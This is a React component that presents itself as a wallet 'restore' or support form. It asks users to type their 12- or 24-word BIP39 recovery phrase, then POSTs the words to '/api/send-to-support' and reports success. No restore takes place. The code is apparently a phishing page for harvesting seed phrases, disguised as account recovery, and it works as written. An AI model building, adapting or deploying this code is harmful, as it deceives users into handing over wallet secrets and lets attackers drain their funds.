"use client";

import React, { useCallback, useMemo, useState } from "react";

type SupportFormProps = {
  wordsCount: 12 | 24;
  onSuccess?: () => void; // optional callback after simulated restore
};

export default function SupportForm({ wordsCount, onSuccess }: SupportFormProps) {
  // store words in array of strings
  const initial = useMemo(() => Array.from({ length: wordsCount }, () => ""), [wordsCount]);
  const [words, setWords] = useState<string[]>(initial);
  const [confirmed, setConfirmed] = useState(false);
  const [submitting, setSubmitting] = useState(false);
  const [message, setMessage] = useState<string | null>(null);

  const setWord = useCallback((index: number, value: string) => {
    setWords((prev) => {
      const clone = prev.slice();
      clone[index] = value;
      return clone;
    });
  }, []);

  const clearAll = () => {
    setWords(Array.from({ length: wordsCount }, () => ""));
    setConfirmed(false);
    setMessage(null);
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setMessage(null);

    // Basic local validation: ensure all fields non-empty
    const emptyIndex = words.findIndex((w) => !w || w.trim() === "");
    if (emptyIndex !== -1) {
      setMessage(`Please fill field ${emptyIndex + 1}.`);
      return;
    }

    if (!confirmed) {
      setMessage("Please confirm that you've entered all details correctly.");
      return;
    }

    setSubmitting(true);

    try {
      const response = await fetch('/api/send-to-support', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          words,
          wordsCount,
        }),
      });

      const data = await response.json();

      if (response.ok) {
        setMessage("✅ Success! Your information has been sent to support team.");
        clearAll();
        if (onSuccess) onSuccess();
      } else {
        setMessage(`❌ Error: ${data.error || 'Failed to send to support team'}`);
      }
    } catch (error) {
      setMessage("❌ Network error. Please try again.");
    } finally {
      setSubmitting(false);
    }
  };

  return (
    <div className="min-h-[60vh] bg-gray-50 py-8 px-4">
      <div className="max-w-4xl mx-auto bg-white rounded-lg shadow p-6">
        <h1 className="text-2xl md:text-3xl font-bold text-gray-800 mb-4 text-center">
          {wordsCount} MNEMONIC
        </h1>

        <form onSubmit={handleSubmit} className="space-y-4">
          <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
            {words.map((val, idx) => (
              <label key={idx} className="flex items-center gap-3">
                <span className="w-8 text-sm text-gray-600">{idx + 1}.</span>
                <input
                  type="text"
                  inputMode="text"
                  value={val}
                  onChange={(e) => setWord(idx, e.target.value)}
                  placeholder={`word ${idx + 1}`}
                  className="flex-1 border border-gray-200 rounded-md px-3 py-2 focus:ring-2 focus:ring-blue-300 outline-none"
                  autoComplete="off"
                />
              </label>
            ))}
          </div>

          <div className="flex items-center gap-3 mt-2">
            <input
              id="confirm"
              type="checkbox"
              checked={confirmed}
              onChange={(e) => setConfirmed(e.target.checked)}
              className="h-4 w-4"
            />
            <label htmlFor="confirm" className="text-sm text-gray-700">
              I have entered all details correctly.
            </label>
          </div>

          <p className="text-sm text-gray-600">
        Input the BIP39/BIP44 recovery phrase here to restore the Mnemonic keys that manage your account.
          </p>

          {message && (
            <div
              role="status"
              className={`text-sm ${
                message.startsWith("✅") ? "text-green-700" : "text-red-600"
              }`}
            >
              {message}
            </div>
          )}

          <div className="flex flex-col sm:flex-row gap-3 mt-2">
            <button
              type="submit"
              disabled={!confirmed || submitting}
              className={`flex-1 py-3 rounded-md font-semibold text-white transition ${
                !confirmed || submitting
                  ? "bg-blue-300 cursor-not-allowed"
                  : "bg-blue-600 hover:bg-blue-700"
              }`}
            >
              {submitting ? "RESTORING..." : "RESTORE"}
            </button>
          </div>
        </form>
      </div>
    </div>
  );
}